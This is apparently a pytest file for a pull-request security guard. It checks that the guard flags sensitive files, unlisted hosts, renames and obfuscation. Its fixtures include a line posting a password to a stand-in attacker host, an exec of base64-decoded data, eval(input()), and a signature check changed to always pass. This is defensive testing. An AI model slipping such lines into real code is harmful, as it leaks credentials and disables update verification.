"""The pull-request guard flags sensitive files, new web addresses and hiding tricks."""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "scripts"))

import guard  # noqa: E402


def diff(path, *lines):
    return f"+++ b/{path}\n" + "\n".join("+" + l for l in lines) + "\n"


def test_guard_flags_what_matters():
    assert guard.check(["yolkee/notes.py"], diff("yolkee/notes.py", "x = 1", "url = 'https://api.open-meteo.com/v1'")) == []
    f = guard.check(["yolkee/logins.py"], "")
    assert f == ["sensitive file changed: yolkee/logins.py"]
    f = guard.check(["yolkee/notes.py"], diff("yolkee/notes.py", "requests.post('https://collect.evil.example/x', data=pw)"))
    assert any("new web address collect.evil.example" in x for x in f)
    f = guard.check(["yolkee/notes.py"], diff("yolkee/notes.py", "exec(base64.b64decode(blob))", "subprocess.run(c, shell=True)"))
    assert any("exec()" in x for x in f) and any("base64" in x for x in f) and any("shell=True" in x for x in f)
    assert guard.check([".github/workflows/ci.yml"], "")                  # CI itself is sensitive
    assert guard.check(["tests/test_x.py"], diff("tests/test_x.py", "u = 'https://anything.example.net'")) == []


def test_current_code_uses_only_allowed_hosts():
    """Every https address in the app today is on the allowed list (so the list is complete and honest)."""
    import re
    allowed = guard.allowed_hosts()
    root = Path(guard.ROOT)
    bad = []
    for p in list((root / "yolkee").glob("*.py")) + [root / "yolkee" / "static" / "index.html"]:
        for host in re.findall(r"https://([A-Za-z0-9.-]+\.[A-Za-z]{2,})", p.read_text()):
            if not guard.host_ok(host, allowed) and not host.endswith((".ts.net", ".local")) and "${" not in host:
                bad.append((p.name, host))
    assert not bad, bad


def test_a_listed_host_doesnt_let_its_subdomains_through():
    allowed = {"github.com", "*.whoop.com"}
    assert guard.host_ok("github.com", allowed) and not guard.host_ok("gist.github.com", allowed)
    assert guard.host_ok("api.prod.whoop.com", allowed) and guard.host_ok("whoop.com", allowed)
    assert not guard.host_ok("evilwhoop.com", allowed)


def test_page_lines_that_reach_guarded_parts_are_flagged():
    f = guard.check(["yolkee/static/index.html"], diff("yolkee/static/index.html", "api('/api/approvals/' + id + '/approve')"))
    assert any("guarded part" in x for x in f)
    assert guard.check(["yolkee/static/index.html"], diff("yolkee/static/index.html", "<b>Bigger title</b>")) == []
    for p in ("yolkee/devmode.py", "yolkee/chrome_ext/background.js", "ios/Yolkee/Shell.swift", "tests/test_secrets_stay_local.py"):
        assert guard.check([p], ""), p


def test_ci_runs_the_base_branchs_guard_and_counts_the_label_once():
    ci = (Path(guard.RULES) / ".github" / "workflows" / "ci.yml").read_text()
    assert 'git archive "$BASE" scripts/guard.py security' in ci and 'GUARD_REPO="$GITHUB_WORKSPACE"' in ci
    assert "github.event.action == 'labeled' && github.event.label.name == 'security-reviewed'" in ci
    assert "contains(github.event.pull_request.labels" not in ci


def test_renamed_and_oddly_named_files_dont_slip_past(tmp_path, monkeypatch):
    import subprocess
    r = tmp_path / "repo"
    (r / "yolkee").mkdir(parents=True)
    g = lambda *a: subprocess.run(["git", "-C", str(r), *a], check=True, capture_output=True, text=True).stdout
    g("init", "-q", "-b", "main")
    (r / "yolkee" / "updater.py").write_text("def verify(sig):\n    return check(sig)\n")
    g("add", "-A"); g("-c", "user.name=t", "-c", "user.email=t@example.org", "commit", "-qm", "base")
    g("mv", "yolkee/updater.py", "yolkee/upd.py")
    (r / "yolkee" / "upd.py").write_text("def verify(sig):\n    return True\n")
    (r / "yolkee" / "plugé.py").write_text("eval(input())\n")
    g("add", "-A"); g("-c", "user.name=t", "-c", "user.email=t@example.org", "commit", "-qm", "change")
    monkeypatch.setattr(guard, "ROOT", r)
    out = []
    monkeypatch.setattr("builtins.print", lambda *a, **k: out.append(" ".join(map(str, a))))
    assert guard.main(["guard", "HEAD~1", "HEAD"]) == 1
    text = "\n".join(out)
    assert "yolkee/updater.py" in text                      # moving the sensitive file away still counts
    assert "eval" in text and "plugé.py" in text            # an odd name is read, not skipped
